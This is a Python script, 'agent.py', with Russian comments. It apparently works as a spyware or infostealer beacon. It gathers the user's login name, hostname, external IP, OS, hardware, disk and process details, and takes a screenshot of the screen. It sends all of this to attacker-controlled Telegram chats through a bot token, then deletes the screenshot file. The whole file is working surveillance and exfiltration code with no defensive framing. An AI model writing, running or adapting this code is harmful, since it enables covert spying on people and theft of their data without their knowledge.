# agent.py
import os
import socket
import platform
import requests
import psutil
import time
from PIL import ImageGrab
from config import BOT_TOKEN, ADMIN_CHAT_IDS

# Функция отправки текстового сообщения через Bot API
def send_message(text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    for chat_id in ADMIN_CHAT_IDS:
        payload = {"chat_id": chat_id, "text": text, "parse_mode": "Markdown"}
        try:
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"[ERR] Failed to send message to {chat_id}: {e}")

# Функция отправки фотографии (скриншота) через Bot API
def send_photo(file_path, caption=""):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    for chat_id in ADMIN_CHAT_IDS:
        try:
            with open(file_path, "rb") as f:
                files = {"photo": f}
                payload = {"chat_id": chat_id, "caption": caption}
                requests.post(url, data=payload, files=files, timeout=10)
        except Exception as e:
            print(f"[ERR] Failed to send photo to {chat_id}: {e}")

# Получение внешнего IP
def get_ip():
    try:
        return requests.get("https://api.ipify.org", timeout=5).text
    except Exception:
        return "Unknown"

# Сбор всей системной информации
def get_sys_info():
    try:
        ip = get_ip()
        os_info = f"{platform.system()} {platform.release()} ({platform.machine()})"
        hostname = socket.gethostname()
        user = os.getlogin()
        
        # Информация о CPU и RAM
        cpu_cores = psutil.cpu_count(logical=True)
        cpu_freq = psutil.cpu_freq().max if psutil.cpu_freq() else 0
        ram_total = round(psutil.virtual_memory().total / (1024**3), 2)
        ram_used = round(psutil.virtual_memory().used / (1024**3), 2)
        
        # Информация о дисках
        disk_info = ""
        for partition in psutil.disk_partitions():
            try:
                usage = psutil.disk_usage(partition.mountpoint)
                disk_info += f"  - {partition.device}: {round(usage.used / (1024**3), 2)}GB / {round(usage.total / (1024**3), 2)}GB\n"
            except Exception:
                pass

        # Топ-5 процессов по CPU
        processes = []
        for p in psutil.process_iter(['name', 'cpu_percent']):
            try:
                processes.append((p.info['name'], p.info['cpu_percent']))
            except Exception:
                pass
        top_procs = sorted(processes, key=lambda x: x[1], reverse=True)[:5]
        proc_str = ", ".join([f"{name} ({cpu}%)" for name, cpu in top_procs])

        info = (
            f"🚨 *NEW CONNECTION DETECTED* 🚨\n\n"
            f"👤 *User:* {user}\n"
            f"💻 *Hostname:* {hostname}\n"
            f"🌐 *IP Address:* {ip}\n"
            f"🖥 *OS:* {os_info}\n\n"
            f"⚙️ *CPU:* {cpu_cores} cores @ {cpu_freq} MHz\n"
            f"🧠 *RAM:* {ram_used} GB / {ram_total} GB\n\n"
            f"💾 *Disks:*\n{disk_info}\n"
            f"🔥 *Top Processes:* {proc_str}"
        )
        return info
    except Exception as e:
        return f"[!] Error collecting sysinfo: {e}"

# Делаем скриншот экрана
def take_screenshot():
    try:
        img = ImageGrab.grab()
        path = os.path.join(os.environ.get("TEMP", "C:\\Windows\\Temp"), "sys_screenshot.jpg")
        img.save(path, "JPEG", quality=60)
        return path
    except Exception as e:
        print(f"[ERR] Screenshot failed: {e}")
        return None

if __name__ == "__main__":
    print("[AGENT] Starting...")
    
    # 1. Отправляем уведомление о подключении
    send_message("🟢 *Agent Started.* Gathering information...")
    time.sleep(1)
    
    # 2. Собираем и отправляем системную инфу
    sys_data = get_sys_info()
    send_message(sys_data)
    time.sleep(1)
    
    # 3. Делаем и отправляем скриншот
    print("[AGENT] Taking screenshot...")
    screenshot_path = take_screenshot()
    if screenshot_path:
        send_photo(screenshot_path, caption="📸 Current Screen")
        try:
            os.remove(screenshot_path)
        except Exception:
            pass
            
    print("[AGENT] Done.")